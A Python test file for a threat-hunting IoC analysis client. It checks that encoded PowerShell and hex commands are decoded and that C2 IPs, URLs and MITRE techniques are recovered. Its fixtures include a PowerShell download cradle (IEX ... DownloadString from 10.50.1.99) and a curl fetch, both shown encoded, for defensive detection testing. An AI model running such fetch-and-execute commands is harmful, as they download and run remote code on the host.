"""analyze_search_results must now recover IoCs/techniques hidden inside encoded commands.

Regression for the live gap: a PowerShell `-EncodedCommand` carrying a C2 (`10.50.1.99`)
previously produced `iocs_found: []` and only `T1027` — the inner C2 and the `T1105`
download-cradle signature were invisible because they only existed base64-encoded.
"""

import base64

from src.clients.common.ioc_analysis import IoCAnalysisClient

CRADLE = "IEX (New-Object Net.WebClient).DownloadString('http://10.50.1.99/cs-range-1')"
ENCODED_CMD = f"powershell.exe -NoProfile -EncodedCommand {base64.b64encode(CRADLE.encode('utf-16le')).decode()}"


def _client() -> IoCAnalysisClient:
    # analysis is pure logic; skip __init__ (no Elasticsearch needed), as the sibling tests do.
    return object.__new__(IoCAnalysisClient)


def _results() -> dict:
    return {
        "hits": {
            "hits": [
                {
                    "_source": {
                        "event": {"code": "4104"},
                        "winlog": {"event_data": {"CommandLine": ENCODED_CMD}},
                    }
                }
            ]
        }
    }


def test_decoded_c2_ip_now_in_iocs_found():
    analysis = _client().analyze_search_results(_results(), context="encoded powershell")
    ip_iocs = [i for i in analysis["iocs_found"] if i["type"] == "ip"]
    assert any(i["value"] == "10.50.1.99" for i in ip_iocs)


def test_decoded_ioc_records_recipe_and_provenance():
    analysis = _client().analyze_search_results(_results(), context="encoded powershell")
    ioc = next(i for i in analysis["iocs_found"] if i.get("value") == "10.50.1.99")
    assert ioc["field"].startswith("decoded:")
    assert ioc["decoded_recipe"]  # e.g. ["base64→utf-16le"] — provenance for the IR report


def test_decoded_url_now_in_iocs_found():
    analysis = _client().analyze_search_results(_results(), context="encoded powershell")
    urls = [i["value"] for i in analysis["iocs_found"] if i["type"] == "url"]
    assert any("10.50.1.99" in u for u in urls)


def test_t1105_mapped_from_decoded_cradle():
    analysis = _client().analyze_search_results(_results(), context="encoded powershell")
    techs = {t["technique_id"] for t in analysis["mitre_attack_techniques"]}
    assert "T1105" in techs  # DownloadString/Net.WebClient recovered from the decoded layer
    assert "T1027" in techs  # the -EncodedCommand wrapper is still flagged


def test_plain_command_unaffected():
    # a non-encoded command must not gain phantom decoded IoCs
    res = {"hits": {"hits": [{"_source": {"winlog": {"event_data": {"CommandLine": "whoami /all"}}}}]}}
    analysis = _client().analyze_search_results(res, context="plain")
    assert not [i for i in analysis["iocs_found"] if i.get("field", "").startswith("decoded:")]


def test_decode_command_tool_backing_method():
    out = _client().decode_command(ENCODED_CMD)
    assert out["decoded"] is True
    assert out["recipe"]  # e.g. ["base64→utf-16le"]
    assert any(i["value"] == "10.50.1.99" for i in out["iocs"])
    assert "T1105" in {t["technique_id"] for t in out["techniques"]}


def test_decode_command_plain_text_returns_not_decoded():
    out = _client().decode_command("Get-Process")
    assert out["decoded"] is False
    assert out.get("iocs", []) == [] or "iocs" not in out


def test_hex_only_command_recovers_ioc():
    # hex payloads carry no base64 marker, but the decoder supports them — the cheap gate
    # must let them through instead of silently dropping the C2 (Codex review of PR #21)
    hexcmd = b"curl http://10.9.8.7/x".hex()
    res = {"hits": {"hits": [{"_source": {"winlog": {"event_data": {"CommandLine": f"cmd.exe /c {hexcmd}"}}}}]}}
    analysis = _client().analyze_search_results(res, context="hex encoded")
    ips = [i for i in analysis["iocs_found"] if i["type"] == "ip"]
    assert any(i["value"] == "10.9.8.7" for i in ips)
    assert any(i["field"].startswith("decoded:") for i in ips)


def test_decode_command_without_ioc_extraction_keeps_techniques():
    # extract_iocs only names IoC extraction; the tool contract lists `techniques`
    # independently, so disabling IoCs must not silently drop T1105 (Codex review of PR #21)
    out = _client().decode_command(ENCODED_CMD, extract_iocs=False)
    assert out["decoded"] is True
    assert "iocs" not in out
    assert "T1105" in {t["technique_id"] for t in out["techniques"]}


def test_hunt_output_message_field_recovers_c2():
    # threat_hunt_search condensed sample_events carry the command in `message` (flat, no
    # _source, no structured command-line field) — the shape that regressed on the MCP path.
    hunt_shaped = {
        "sample_events": [
            {
                "@timestamp": "2026-07-19T10:43:19Z",
                "code": "4103",
                "name": "host1",
                "message": f"Engine state changed. Details: {ENCODED_CMD}",
            }
        ],
        "summary": {"total_hits": 1},
    }
    analysis = _client().analyze_search_results(hunt_shaped, context="hunt output")
    ips = [i["value"] for i in analysis["iocs_found"] if i["type"] == "ip"]
    assert "10.50.1.99" in ips
    assert "T1105" in {t["technique_id"] for t in analysis["mitre_attack_techniques"]}
